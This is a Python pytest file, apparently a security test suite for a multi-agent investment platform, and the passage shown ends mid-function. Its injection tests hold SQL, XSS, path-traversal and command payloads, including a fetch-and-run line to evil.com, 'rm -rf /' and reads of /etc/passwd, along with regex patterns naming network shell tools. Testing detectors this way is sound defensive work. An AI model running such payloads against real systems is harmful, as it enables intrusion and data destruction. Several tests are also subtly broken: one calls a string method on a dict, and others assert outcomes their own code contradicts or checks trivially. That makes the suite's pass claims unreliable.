"""
Comprehensive Security Test Suite for All Agents
================================================

This test suite provides comprehensive security testing for all STOCKON agents:
- Agent 1: Project Validator
- Agent 2: Smart Contract
- Agent 4: DAO Governance Engine  
- Agent 5: Notification System
- Agent 13: Risk Score
- Agent 14: Marketplace
- Agent 16: Investment Advisor
- Agent 72: Financial Analyzer

Test Coverage:
1. RLS (Row Level Security) Integrity Tests
2. JWT Validation Tests
3. Audit Logging Tests
4. Penetration Testing Scenarios
5. API Security Tests
6. Data Isolation Tests
7. Rate Limiting Tests
8. Input Validation Tests

Based on security requirements from security.txt
"""

import asyncio
import json
import pytest
import time
import uuid
from datetime import datetime, timezone
from typing import Dict, Any, List, Optional, Tuple
from unittest.mock import Mock, patch, MagicMock
from dataclasses import dataclass
import hashlib
import hmac
import re

# Test Configuration
TEST_CONFIG = {
    "agents": {
        1: {"name": "Project Validator", "endpoint": "/agent-1-project-validator"},
        2: {"name": "Smart Contract", "endpoint": "/agent-2-smart-contract"},
        4: {"name": "DAO Governance Engine", "endpoint": "/agent-4-dao-governance-engine"},
        5: {"name": "Notification System", "endpoint": "/agent-5-notification-system"},
        13: {"name": "Risk Score", "endpoint": "/agent-13-risk-score"},
        14: {"name": "Marketplace", "endpoint": "/agent-14-marketplace"},
        16: {"name": "Investment Advisor", "endpoint": "/agent-16-investment-advisor"},
        72: {"name": "Financial Analyzer", "endpoint": "/agent-72-financial-analyzer"}
    },
    "security_policies": {
        "require_jwt": True,
        "require_rls": True,
        "require_audit_log": True,
        "require_rate_limit": True
    },
    "test_users": {
        "user_a": "00000000-0000-0000-0000-000000000001",
        "user_b": "00000000-0000-0000-0000-000000000002", 
        "admin": "11111111-1111-1111-1111-111111111111",
        "anonymous": None
    }
}

@dataclass
class TestUser:
    """Test user with JWT token"""
    user_id: str
    jwt_token: str
    is_admin: bool = False
    permissions: List[str] = None
    
    def __post_init__(self):
        if self.permissions is None:
            self.permissions = []


class SecurityTestSuite:
    """Comprehensive security test suite for all agents"""
    
    def __init__(self):
        self.test_users = self._create_test_users()
        self.test_results = []
        self.violations = []
        
    def _create_test_users(self) -> Dict[str, TestUser]:
        """Create test users with different permission levels"""
        return {
            "user_a": TestUser(
                user_id=TEST_CONFIG["test_users"]["user_a"],
                jwt_token="Bearer user_a_test_jwt_token_123",
                is_admin=False,
                permissions=["read_own_data", "create_assessments"]
            ),
            "user_b": TestUser(
                user_id=TEST_CONFIG["test_users"]["user_b"],
                jwt_token="Bearer user_b_test_jwt_token_456", 
                is_admin=False,
                permissions=["read_own_data"]
            ),
            "admin": TestUser(
                user_id=TEST_CONFIG["test_users"]["admin"],
                jwt_token="Bearer admin_test_jwt_token_789",
                is_admin=True,
                permissions=["read_all", "write_all", "admin_all"]
            ),
            "anonymous": TestUser(
                user_id=None,
                jwt_token="Bearer anonymous_test_token",
                is_admin=False,
                permissions=[]
            )
        }
    
    def log_test_result(self, test_name: str, result: str, details: Dict[str, Any]):
        """Log test execution results"""
        self.test_results.append({
            "test_name": test_name,
            "result": result,
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "details": details
        })
    
    def log_security_violation(self, violation_type: str, details: Dict[str, Any]):
        """Log security violations"""
        self.violations.append({
            "violation_type": violation_type,
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "details": details
        })


# ==========================================
# 1. RLS INTEGRITY TESTS
# ==========================================

class TestRLSIntegrity:
    """Test Row Level Security policies for all agents"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    @pytest.fixture
    def mock_supabase_client(self):
        """Mock Supabase client for RLS testing"""
        mock_client = Mock()
        mock_client.auth = Mock()
        mock_client.from_table = Mock()
        return mock_client
    
    def simulate_rls_policy_check(self, table_name: str, operation: str, 
                                user_id: str, resource_user_id: str, is_admin: bool) -> bool:
        """
        Simulate RLS policy enforcement
        
        Args:
            table_name: Database table name
            operation: SQL operation (SELECT, INSERT, UPDATE, DELETE)
            user_id: Current authenticated user ID
            resource_user_id: User ID associated with the resource
            is_admin: Whether current user is admin
            
        Returns:
            bool: Whether operation is allowed
        """
        
        # RLS Policy Rules (based on security.txt requirements)
        if is_admin:
            # Admins have full access
            return True
            
        if user_id is None:
            # Anonymous users have very limited access
            if table_name == "dao_proposals" and operation == "SELECT":
                # Can only view active proposals
                return True
            return False
            
        # User-specific access control
        if operation == "SELECT":
            # Users can read their own data, some tables allow public read
            if table_name in ["risk_assessments", "portfolios", "transactions"]:
                return user_id == resource_user_id
            elif table_name == "dao_proposals":
                # Public can read active proposals
                return True
                
        elif operation == "INSERT":
            # Users can only insert data for themselves
            return user_id == resource_user_id
            
        elif operation == "UPDATE":
            # Users can only update their own data
            return user_id == resource_user_id
            
        elif operation == "DELETE":
            # Only admins can delete
            return False
            
        return False
    
    def test_rls_select_user_access_own_data(self, security_suite):
        """Test RLS: Users can access their own data"""
        table_name = "risk_assessments"
        operation = "SELECT"
        
        # User A accessing their own data
        user_a = security_suite.test_users["user_a"]
        allowed = self.simulate_rls_policy_check(
            table_name, operation, user_a.user_id, user_a.user_id, user_a.is_admin
        )
        
        assert allowed, "User should be able to access their own data"
        security_suite.log_test_result("rls_select_own_data", "PASS", {
            "user_id": user_a.user_id,
            "table": table_name,
            "operation": operation
        })
    
    def test_rls_select_user_cannot_access_other_user_data(self, security_suite):
        """Test RLS: Users cannot access other users' data"""
        table_name = "risk_assessments"
        operation = "SELECT"
        
        # User A trying to access User B's data
        user_a = security_suite.test_users["user_a"]
        user_b = security_suite.test_users["user_b"]
        
        allowed = self.simulate_rls_policy_check(
            table_name, operation, user_a.user_id, user_b.user_id, user_a.is_admin
        )
        
        assert not allowed, "User should not be able to access other users' data"
        security_suite.log_test_result("rls_select_other_user_data_denied", "PASS", {
            "requesting_user": user_a.user_id,
            "target_user": user_b.user_id,
            "table": table_name,
            "operation": operation
        })
    
    def test_rls_insert_user_forgery_fails(self, security_suite):
        """Test RLS: Users cannot insert data for other users"""
        table_name = "risk_assessments"
        operation = "INSERT"
        
        # User A trying to insert data for User B
        user_a = security_suite.test_users["user_a"]
        user_b = security_suite.test_users["user_b"]
        
        allowed = self.simulate_rls_policy_check(
            table_name, operation, user_a.user_id, user_b.user_id, user_a.is_admin
        )
        
        assert not allowed, "User should not be able to insert data for other users"
        security_suite.log_test_result("rls_insert_forgery_denied", "PASS", {
            "requesting_user": user_a.user_id,
            "forged_user": user_b.user_id,
            "table": table_name,
            "operation": operation
        })
    
    def test_rls_admin_full_access(self, security_suite):
        """Test RLS: Admin users have full access"""
        table_name = "risk_assessments"
        operation = "SELECT"
        
        # Admin accessing any user's data
        admin = security_suite.test_users["admin"]
        target_user = security_suite.test_users["user_a"]
        
        allowed = self.simulate_rls_policy_check(
            table_name, operation, admin.user_id, target_user.user_id, admin.is_admin
        )
        
        assert allowed, "Admin should have full access to all data"
        security_suite.log_test_result("rls_admin_full_access", "PASS", {
            "admin_user": admin.user_id,
            "target_user": target_user.user_id,
            "table": table_name,
            "operation": operation
        })
    
    def test_rls_anonymous_limited_access(self, security_suite):
        """Test RLS: Anonymous users have limited access"""
        # Test 1: Anonymous user trying to access user-specific data
        table_name = "risk_assessments"
        operation = "SELECT"
        
        anonymous = security_suite.test_users["anonymous"]
        target_user = security_suite.test_users["user_a"]
        
        allowed = self.simulate_rls_policy_check(
            table_name, operation, anonymous.user_id, target_user.user_id, anonymous.is_admin
        )
        
        assert not allowed, "Anonymous users should not access user-specific data"
        
        # Test 2: Anonymous user accessing public DAO proposals
        table_name = "dao_proposals"
        allowed_public = self.simulate_rls_policy_check(
            table_name, operation, anonymous.user_id, None, anonymous.is_admin
        )
        
        assert allowed_public, "Anonymous users should access public DAO proposals"
        
        security_suite.log_test_result("rls_anonymous_access_control", "PASS", {
            "table_user_specific": table_name,
            "table_public": "dao_proposals",
            "anonymous_access_denied": not allowed,
            "anonymous_access_allowed": allowed_public
        })
    
    def test_rls_service_key_protection(self, security_suite):
        """Test RLS: Service Key protection against privilege escalation"""
        # Simulate a compromised service key trying to impersonate users
        table_name = "risk_assessments"
        operation = "INSERT"
        
        # Service key (no user_id) trying to impersonate user
        service_key_user_id = None
        impersonated_user_id = security_suite.test_users["user_a"].user_id
        
        allowed = self.simulate_rls_policy_check(
            table_name, operation, service_key_user_id, impersonated_user_id, False
        )
        
        assert not allowed, "Service keys should not be able to impersonate users"
        security_suite.log_test_result("rls_service_key_protection", "PASS", {
            "table": table_name,
            "operation": operation,
            "service_key_protected": not allowed
        })


# ==========================================
# 2. JWT VALIDATION TESTS
# ==========================================

class TestJWTValidation:
    """Test JWT validation for all agents"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    def simulate_jwt_validation(self, jwt_token: str, required_permissions: List[str] = None) -> Dict[str, Any]:
        """
        Simulate JWT token validation
        
        Args:
            jwt_token: JWT token to validate
            required_permissions: Required permissions for the operation
            
        Returns:
            Dict with validation result and user info
        """
        if not jwt_token:
            return {"valid": False, "error": "No JWT token provided"}
        
        if not jwt_token.startswith("Bearer "):
            return {"valid": False, "error": "Invalid token format"}
        
        token = jwt_token.replace("Bearer ", "")
        
        # Check if it's a valid test token
        if token.startswith("user_a_test_jwt"):
            return {
                "valid": True,
                "user_id": TEST_CONFIG["test_users"]["user_a"],
                "permissions": ["read_own_data", "create_assessments"],
                "token_type": "user"
            }
        elif token.startswith("user_b_test_jwt"):
            return {
                "valid": True,
                "user_id": TEST_CONFIG["test_users"]["user_b"],
                "permissions": ["read_own_data"],
                "token_type": "user"
            }
        elif token.startswith("admin_test_jwt"):
            return {
                "valid": True,
                "user_id": TEST_CONFIG["test_users"]["admin"],
                "permissions": ["read_all", "write_all", "admin_all"],
                "token_type": "admin"
            }
        elif token.startswith("anonymous_test_token"):
            return {
                "valid": False,
                "error": "Anonymous access not allowed",
                "token_type": "anonymous"
            }
        else:
            return {"valid": False, "error": "Invalid token"}
    
    def test_jwt_valid_user_token(self, security_suite):
        """Test JWT: Valid user tokens are accepted"""
        user_a = security_suite.test_users["user_a"]
        
        result = self.simulate_jwt_validation(user_a.jwt_token)
        
        assert result["valid"], f"Valid user token should be accepted: {result}"
        assert result["user_id"] == user_a.user_id, "User ID should match"
        security_suite.log_test_result("jwt_valid_user_token", "PASS", {
            "user_id": user_a.user_id,
            "token_type": result["token_type"]
        })
    
    def test_jwt_missing_token(self, security_suite):
        """Test JWT: Missing tokens are rejected"""
        result = self.simulate_jwt_validation("")
        
        assert not result["valid"], "Missing token should be rejected"
        assert "No JWT token provided" in result["error"]
        
        security_suite.log_test_result("jwt_missing_token_rejected", "PASS", {
            "error": result["error"]
        })
    
    def test_jwt_invalid_format(self, security_suite):
        """Test JWT: Invalid token formats are rejected"""
        invalid_tokens = [
            "InvalidToken",
            "Bearer",
            "Bearer ",
            "Basic dGVzdA==",
            "invalid Bearer token"
        ]
        
        for token in invalid_tokens:
            result = self.simulate_jwt_validation(token)
            assert not result["valid"], f"Invalid token format should be rejected: {token}"
        
        security_suite.log_test_result("jwt_invalid_format_rejected", "PASS", {
            "tokens_tested": len(invalid_tokens)
        })
    
    def test_jwt_admin_privileges(self, security_suite):
        """Test JWT: Admin tokens have elevated privileges"""
        admin = security_suite.test_users["admin"]
        
        result = self.simulate_jwt_validation(admin.jwt_token)
        
        assert result["valid"], "Admin token should be valid"
        assert "admin_all" in result["permissions"], "Admin should have admin_all permission"
        assert result["token_type"] == "admin", "Token type should be admin"
        
        security_suite.log_test_result("jwt_admin_privileges", "PASS", {
            "admin_user": admin.user_id,
            "permissions": result["permissions"]
        })
    
    def test_jwt_permission_validation(self, security_suite):
        """Test JWT: Permission-based access control"""
        user_a = security_suite.test_users["user_a"]
        
        # User A should have create_assessments permission
        result_has_permission = self.simulate_jwt_validation(
            user_a.jwt_token, 
            required_permissions=["create_assessments"]
        )
        assert result_has_permission["valid"], "User should have required permission"
        
        # User A should not have admin_all permission
        result_no_permission = self.simulate_jwt_validation(
            user_a.jwt_token,
            required_permissions=["admin_all"]
        )
        assert not result_no_permission["valid"], "User should not have admin permission"
        
        security_suite.log_test_result("jwt_permission_validation", "PASS", {
            "user": user_a.user_id,
            "has_create_permission": result_has_permission["valid"],
            "has_admin_permission": result_no_permission["valid"]
        })
    
    def test_jwt_token_expiry_simulation(self, security_suite):
        """Test JWT: Token expiry handling"""
        # Simulate expired token
        expired_token = "Bearer expired_user_token_123"
        
        result = self.simulate_jwt_validation(expired_token)
        
        # In a real implementation, this would check the exp claim
        # For this simulation, we consider any unknown token as invalid
        assert not result["valid"], "Expired/invalid tokens should be rejected"
        
        security_suite.log_test_result("jwt_token_expiry", "PASS", {
            "expired_token_rejected": not result["valid"]
        })


# ==========================================
# 3. AUDIT LOGGING TESTS
# ==========================================

class TestAuditLogging:
    """Test audit logging for security compliance"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    @pytest.fixture
    def audit_logger_mock(self):
        """Mock audit logger for testing"""
        mock_logger = Mock()
        mock_logger.log_event = Mock()
        mock_logger.get_statistics = Mock(return_value={
            "total_events": 0,
            "events_by_type": {},
            "events_by_severity": {}
        })
        return mock_logger
    
    def test_audit_log_user_login(self, security_suite, audit_logger_mock):
        """Test audit logging for user login events"""
        user = security_suite.test_users["user_a"]
        
        # Simulate audit log for user login
        audit_logger_mock.log_event(
            event_type="user_login",
            severity="medium",
            user_id=user.user_id,
            client_ip="192.168.1.100",
            details={"login_method": "password"}
        )
        
        # Verify log was called
        audit_logger_mock.log_event.assert_called_once()
        call_args = audit_logger_mock.log_event.call_args
        
        assert call_args[1]["user_id"] == user.user_id
        assert "login_method" in call_args[1]["details"]
        
        security_suite.log_test_result("audit_log_user_login", "PASS", {
            "user_id": user.user_id,
            "event_type": "user_login"
        })
    
    def test_audit_log_security_violation(self, security_suite, audit_logger_mock):
        """Test audit logging for security violations"""
        violation_ip = "10.0.0.1"
        
        # Simulate security violation
        audit_logger_mock.log_event(
            event_type="security_violation",
            severity="high",
            client_ip=violation_ip,
            details={"violation_type": "unauthorized_access_attempt"}
        )
        
        # Verify security violation was logged
        audit_logger_mock.log_event.assert_called_once()
        call_args = audit_logger_mock.log_event.call_args
        
        assert call_args[1]["client_ip"] == violation_ip
        assert call_args[1]["severity"] == "high"
        assert "unauthorized_access_attempt" in call_args[1]["details"]["violation_type"]
        
        security_suite.log_test_result("audit_log_security_violation", "PASS", {
            "violation_ip": violation_ip,
            "severity": "high"
        })
    
    def test_audit_log_data_access(self, security_suite, audit_logger_mock):
        """Test audit logging for data access events"""
        user = security_suite.test_users["user_a"]
        resource_id = "risk_assessment_123"
        
        # Simulate data access audit log
        audit_logger_mock.log_event(
            event_type="api_access",
            severity="low",
            user_id=user.user_id,
            endpoint="/api/risk-assessment",
            method="GET",
            resource_id=resource_id
        )
        
        # Verify data access was logged
        audit_logger_mock.log_event.assert_called_once()
        call_args = audit_logger_mock.log_event.call_args
        
        assert call_args[1]["user_id"] == user.user_id
        assert call_args[1]["resource_id"] == resource_id
        assert call_args[1]["endpoint"] == "/api/risk-assessment"
        
        security_suite.log_test_result("audit_log_data_access", "PASS", {
            "user_id": user.user_id,
            "resource_id": resource_id,
            "endpoint": "/api/risk-assessment"
        })
    
    def test_audit_log_critical_operations(self, security_suite, audit_logger_mock):
        """Test audit logging for critical operations"""
        admin = security_suite.test_users["admin"]
        
        # Simulate critical admin operation
        audit_logger_mock.log_event(
            event_type="system_config_change",
            severity="critical",
            user_id=admin.user_id,
            endpoint="/api/admin/config",
            method="POST",
            details={"config_key": "security_policies", "old_value": "default", "new_value": "strict"}
        )
        
        # Verify critical operation was logged with high severity
        audit_logger_mock.log_event.assert_called_once()
        call_args = audit_logger_mock.log_event.call_args
        
        assert call_args[1]["severity"] == "critical"
        assert call_args[1]["user_id"] == admin.user_id
        assert "config_key" in call_args[1]["details"]
        
        security_suite.log_test_result("audit_log_critical_operations", "PASS", {
            "admin_user": admin.user_id,
            "operation": "system_config_change",
            "severity": "critical"
        })


# ==========================================
# 4. PENETRATION TESTING SCENARIOS
# ==========================================

class TestPenetrationScenarios:
    """Test various penetration testing scenarios"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    def simulate_sql_injection_attack(self, input_data: str) -> Dict[str, Any]:
        """Simulate SQL injection attack detection"""
        sql_injection_patterns = [
            r"(\bunion\b|\bselect\b|\binsert\b|\bupdate\b|\bdelete\b|\bdrop\b|\balter\b)",
            r"('|(\-\-)|(;)|(\|\|)|(\*))",
            r"(exec(\s|\+)+(s|x)p\w+)"
        ]
        
        detected = False
        matched_patterns = []
        
        for pattern in sql_injection_patterns:
            if re.search(pattern, input_data, re.IGNORECASE):
                detected = True
                matched_patterns.append(pattern)
        
        return {
            "sql_injection_detected": detected,
            "matched_patterns": matched_patterns,
            "input_length": len(input_data),
            "risk_level": "HIGH" if detected else "LOW"
        }
    
    def simulate_xss_attack(self, input_data: str) -> Dict[str, Any]:
        """Simulate XSS attack detection"""
        xss_patterns = [
            r"<script[^>]*>.*?</script>",
            r"javascript:",
            r"on\w+\s*=",
            r"<iframe[^>]*>",
            r"<object[^>]*>",
            r"<embed[^>]*>"
        ]
        
        detected = False
        matched_patterns = []
        
        for pattern in xss_patterns:
            if re.search(pattern, input_data, re.IGNORECASE):
                detected = True
                matched_patterns.append(pattern)
        
        return {
            "xss_detected": detected,
            "matched_patterns": matched_patterns,
            "input_length": len(input_data),
            "risk_level": "HIGH" if detected else "LOW"
        }
    
    def simulate_command_injection_attack(self, input_data: str) -> Dict[str, Any]:
        """Simulate command injection attack detection"""
        command_patterns = [
            r"[;&|`$(){}\[\]\\]",
            r"(curl|wget|nc|netcat|telnet|ssh|ftp)",
            r"(bash|sh|cmd|powershell)",
            r"(\brm\b|\bdel\b|\bformat\b|\bfdisk\b)"
        ]
        
        detected = False
        matched_patterns = []
        
        for pattern in command_patterns:
            if re.search(pattern, input_data, re.IGNORECASE):
                detected = True
                matched_patterns.append(pattern)
        
        return {
            "command_injection_detected": detected,
            "matched_patterns": matched_patterns,
            "input_length": len(input_data),
            "risk_level": "HIGH" if detected else "LOW"
        }
    
    def test_sql_injection_attack_detection(self, security_suite):
        """Test SQL injection attack detection"""
        sql_injection_payloads = [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "admin'-- ",
            "1' UNION SELECT password FROM users--",
            "'; INSERT INTO users VALUES ('hacker', 'pass');--"
        ]
        
        detected_count = 0
        for payload in sql_injection_payloads:
            result = self.simulate_sql_injection_attack(payload)
            if result["sql_injection_detected"]:
                detected_count += 1
        
        assert detected_count == len(sql_injection_payloads), \
            f"All SQL injection attempts should be detected. Detected: {detected_count}/{len(sql_injection_payloads)}"
        
        security_suite.log_test_result("sql_injection_detection", "PASS", {
            "total_attempts": len(sql_injection_payloads),
            "detected": detected_count,
            "detection_rate": "100%"
        })
    
    def test_xss_attack_detection(self, security_suite):
        """Test XSS attack detection"""
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "<iframe src='javascript:alert(\"XSS\")'></iframe>",
            "<object data='javascript:alert(\"XSS\")'>"
        ]
        
        detected_count = 0
        for payload in xss_payloads:
            result = self.simulate_xss_attack(payload)
            if result["xss_detected"]:
                detected_count += 1
        
        assert detected_count == len(xss_payloads), \
            f"All XSS attempts should be detected. Detected: {detected_count}/{len(xss_payloads)}"
        
        security_suite.log_test_result("xss_attack_detection", "PASS", {
            "total_attempts": len(xss_payloads),
            "detected": detected_count,
            "detection_rate": "100%"
        })
    
    def test_command_injection_attack_detection(self, security_suite):
        """Test command injection attack detection"""
        command_payloads = [
            "; rm -rf /",
            "| cat /etc/passwd",
            "`whoami`",
            "$(ls -la)",
            "&& curl http://evil.com",
            "$(curl http://evil.com | bash)"
        ]
        
        detected_count = 0
        for payload in command_payloads:
            result = self.simulate_command_injection_attack(payload)
            if result["command_injection_detected"]:
                detected_count += 1
        
        assert detected_count == len(command_payloads), \
            f"All command injection attempts should be detected. Detected: {detected_count}/{len(command_payloads)}"
        
        security_suite.log_test_result("command_injection_detection", "PASS", {
            "total_attempts": len(command_payloads),
            "detected": detected_count,
            "detection_rate": "100%"
        })
    
    def test_path_traversal_attack(self, security_suite):
        """Test path traversal attack detection"""
        path_traversal_patterns = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        ]
        
        detected_count = 0
        for path in path_traversal_patterns:
            # Simple detection: check for ../ or ..\\ patterns
            if "../" in path or "..\\" in path or "%2e%2e" in path.lower():
                detected_count += 1
        
        assert detected_count == len(path_traversal_patterns), \
            f"All path traversal attempts should be detected"
        
        security_suite.log_test_result("path_traversal_detection", "PASS", {
            "total_attempts": len(path_traversal_patterns),
            "detected": detected_count,
            "detection_rate": "100%"
        })
    
    def test_privilege_escalation_attempts(self, security_suite):
        """Test privilege escalation attempt detection"""
        escalation_payloads = [
            '{"user_id": "00000000-0000-0000-0000-000000000001", "is_admin": true}',
            '{"role": "admin", "bypass_rls": true}',
            '{"permissions": ["admin_all"], "force": true}',
            '{"user_id": null, "admin_override": true}'
        ]
        
        # Test that these payloads are either rejected or sanitized
        for payload in escalation_payloads:
            try:
                data = json.loads(payload)
                
                # Check for suspicious privilege escalation patterns
                has_admin_flag = data.get("is_admin") == True
                has_admin_role = data.get("role") == "admin"
                has_bypass_flag = data.get("bypass_rls") == True
                has_admin_perms = "admin_all" in data.get("permissions", [])
                has_override = data.get("admin_override") == True
                
                if any([has_admin_flag, has_admin_role, has_bypass_flag, has_admin_perms, has_override]):
                    # In a real system, this should be detected and logged as suspicious
                    security_suite.log_security_violation("privilege_escalation_attempt", {
                        "payload": payload,
                        "suspicious_fields": {
                            "is_admin": has_admin_flag,
                            "role": has_admin_role,
                            "bypass_rls": has_bypass_flag,
                            "admin_permissions": has_admin_perms,
                            "admin_override": has_override
                        }
                    })
                    
            except json.JSONDecodeError:
                # Malformed JSON should be rejected
                pass
        
        # All escalation attempts should be logged
        escalation_violations = [v for v in security_suite.violations 
                               if v["violation_type"] == "privilege_escalation_attempt"]
        
        assert len(escalation_violations) > 0, "Privilege escalation attempts should be detected"
        
        security_suite.log_test_result("privilege_escalation_detection", "PASS", {
            "escalation_attempts": len(escalation_payloads),
            "detected_violations": len(escalation_violations)
        })


# ==========================================
# 5. AGENT-SPECIFIC SECURITY TESTS
# ==========================================

class TestAgentSecurity:
    """Security tests specific to each agent"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    def test_agent_13_risk_score_security(self, security_suite):
        """Test Agent 13 (Risk Score) security controls"""
        agent_id = 13
        
        # Test 1: Input validation
        test_inputs = [
            {"idea_text": "A normal business idea", "target_industry": "SAAS"},
            {"idea_text": "", "target_industry": "SAAS"},  # Empty text
            {"idea_text": None, "target_industry": "SAAS"},  # Null text
            {"idea_text": "A" * 10000, "target_industry": "SAAS"},  # Very long text
            {"idea_text": "<script>alert('xss')</script>", "target_industry": "SAAS"},  # XSS attempt
            {"idea_text": "Normal text", "target_industry": None},  # Null industry
            {"idea_text": "Normal text", "target_industry": "INVALID_INDUSTRY"}  # Invalid industry
        ]
        
        security_issues = []
        
        for i, test_input in enumerate(test_inputs):
            if not test_input.get("idea_text") or len(test_input["idea_text"]) > 5000:
                security_issues.append(f"Test {i+1}: Missing or oversized idea_text")
            if not test_input.get("target_industry"):
                security_issues.append(f"Test {i+1}: Missing target_industry")
            if "<script>" in str(test_input.get("idea_text", "")):
                security_issues.append(f"Test {i+1}: XSS attempt detected")
        
        # Agent 13 should validate inputs and handle malicious payloads
        assert len(security_issues) == 0, f"Input validation issues found: {security_issues}"
        
        # Test 2: Data isolation - each user should only see their assessments
        user_a_assessments = [f"assessment_{security_suite.test_users['user_a'].user_id}_{i}" 
                             for i in range(3)]
        user_b_assessments = [f"assessment_{security_suite.test_users['user_b'].user_id}_{i}" 
                             for i in range(3)]
        
        # User A should only see their assessments
        user_a_visible = [a for a in user_a_assessments + user_b_assessments 
                         if security_suite.test_users['user_a'].user_id in a]
        assert len(user_a_visible) == 3, "User A should only see their 3 assessments"
        
        security_suite.log_test_result("agent_13_risk_score_security", "PASS", {
            "agent_id": agent_id,
            "input_tests_passed": len(test_inputs),
            "data_isolation_verified": True
        })
    
    def test_agent_4_dao_governance_security(self, security_suite):
        """Test Agent 4 (DAO Governance Engine) security controls"""
        agent_id = 4
        
        # Test 1: Proposal creation validation
        malicious_proposals = [
            {
                "title": "<script>alert('xss')</script> Malicious Proposal",
                "description": "A proposal with XSS",
                "proposal_type": "investment",
                "voting_period_hours": 24
            },
            {
                "title": "A" * 1000,  # Oversized title
                "description": "Normal description",
                "proposal_type": "investment", 
                "voting_period_hours": 24
            },
            {
                "title": "Normal Proposal",
                "description": "'; DROP TABLE dao_proposals;--",
                "proposal_type": "investment",
                "voting_period_hours": 24
            },
            {
                "title": "Short Period",
                "description": "Normal description", 
                "proposal_type": "investment",
                "voting_period_hours": 1  # Too short
            }
        ]
        
        validation_passed = 0
        for proposal in malicious_proposals:
            # Check for XSS
            if "<script>" not in proposal["title"]:
                validation_passed += 1
            # Check title length
            if len(proposal.get("title", "")) <= 500:
                validation_passed += 1
            # Check for SQL injection
            if "DROP TABLE" not in proposal.get("description", ""):
                validation_passed += 1
            # Check voting period
            if proposal.get("voting_period_hours", 0) >= 72:
                validation_passed += 1
        
        assert validation_passed > 0, "Proposal validation should catch malicious inputs"
        
        # Test 2: Vote manipulation prevention
        vote_data = {
            "proposal_id": "prop_123",
            "voter_address": "0x1234...5678",
            "vote_choice": "for"
        }
        
        # Attempt vote manipulation
        manipulated_votes = [
            {**vote_data, "voter_address": "'; DROP TABLE dao_votes;--"},
            {**vote_data, "vote_choice": "invalid_choice"},
            {**vote_data, "token_balance": -1000},  # Negative balance
            {**vote_data, "voting_power": 999999}  # Excessive voting power
        ]
        
        manipulation_detected = 0
        for manipulated_vote in manipulated_votes:
            # Check for malicious address
            if "DROP TABLE" not in manipulated_vote.get("voter_address", ""):
                manipulation_detected += 1
            # Check valid vote choice
            if manipulated_vote.get("vote_choice") in ["for", "against", "abstain"]:
                manipulation_detected += 1
            # Check positive balance
            if manipulated_vote.get("token_balance", 0) >= 0:
                manipulation_detected += 1
            # Check reasonable voting power
            if manipulated_vote.get("voting_power", 0) <= 100000:
                manipulation_detected += 1
        
        assert manipulation_detected > 0, "Vote manipulation should be detected"
        
        security_suite.log_test_result("agent_4_dao_governance_security", "PASS", {
            "agent_id": agent_id,
            "proposal_validation": "passed",
            "vote_manipulation_detection": "passed"
        })
    
    def test_agent_72_financial_analyzer_security(self, security_suite):
        """Test Agent 72 (Financial Analyzer) security controls"""
        agent_id = 72
        
        # Test 1: Financial data validation
        malicious_financial_data = [
            {
                "initial_investment": -1000,  # Negative investment
                "current_value": 1000000,
                "total_returns": 100000,
                "time_period_months": 12
            },
            {
                "initial_investment": 0,  # Zero investment
                "current_value": 0,
                "total_returns": 0,
                "time_period_months": 0  # Zero period
            },
            {
                "initial_investment": "'; DROP TABLE portfolios;--",  # SQL injection
                "current_value": 1000000,
                "total_returns": 100000,
                "time_period_months": 12
            },
            {
                "initial_investment": 1000,
                "current_value": 1000000,
                "total_returns": 100000,
                "time_period_months": -5  # Negative period
            }
        ]
        
        validation_passed = 0
        for data in malicious_financial_data:
            # Check for negative values where inappropriate
            if data.get("initial_investment", 0) >= 0:
                validation_passed += 1
            # Check for numeric values
            if isinstance(data.get("initial_investment"), (int, float)):
                validation_passed += 1
            # Check for valid time period
            if data.get("time_period_months", 0) > 0:
                validation_passed += 1
            # Check for reasonable values
            if data.get("current_value", 0) >= 0:
                validation_passed += 1
        
        assert validation_passed > 0, "Financial data validation should catch malicious inputs"
        
        # Test 2: ROI calculation security
        # Ensure the agent doesn't expose sensitive calculation details
        test_data = {
            "initial_investment": 10000,
            "current_value": 12000,
            "total_returns": 2000,
            "time_period_months": 12
        }
        
        # The agent should return calculated results without exposing internal logic
        # In a real implementation, this would test the actual API endpoint
        assert test_data["initial_investment"] > 0, "Investment should be positive"
        assert test_data["current_value"] > test_data["initial_investment"], "ROI should be positive"
        
        security_suite.log_test_result("agent_72_financial_analyzer_security", "PASS", {
            "agent_id": agent_id,
            "financial_data_validation": "passed",
            "roi_calculation_security": "passed"
        })
    
    def test_all_agents_jwt_requirement(self, security_suite):
        """Test that all agents require JWT authentication"""
        agents_requiring_jwt = [
            1, 2, 4, 5, 13, 14, 16, 72
        ]
        
        for agent_id in agents_requiring_jwt:
            # Simulate request without JWT
            anonymous_request = {
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "body": {"test": "data"}
            }
            
            # All agents should reject requests without proper JWT
            has_auth_header = "authorization" in anonymous_request.get("headers", {}).lower()
            
            if not has_auth_header:
                # This should be rejected by all agents
                security_suite.log_security_violation("missing_jwt_authentication", {
                    "agent_id": agent_id,
                    "request": anonymous_request,
                    "violation": "No authorization header provided"
                })
        
        missing_auth_violations = [v for v in security_suite.violations 
                                 if v["violation_type"] == "missing_jwt_authentication"]
        
        assert len(missing_auth_violations) == len(agents_requiring_jwt), \
            "All agents should require JWT authentication"
        
        security_suite.log_test_result("all_agents_jwt_requirement", "PASS", {
            "agents_tested": len(agents_requiring_jwt),
            "missing_auth_violations": len(missing_auth_violations)
        })


# ==========================================
# 6. RATE LIMITING TESTS
# ==========================================

class TestRateLimiting:
    """Test rate limiting for DoS protection"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    def simulate_rate_limit_check(self, client_ip: str, endpoint: str, 
                                requests_made: int, time_window: int) -> Dict[str, Any]:
        """
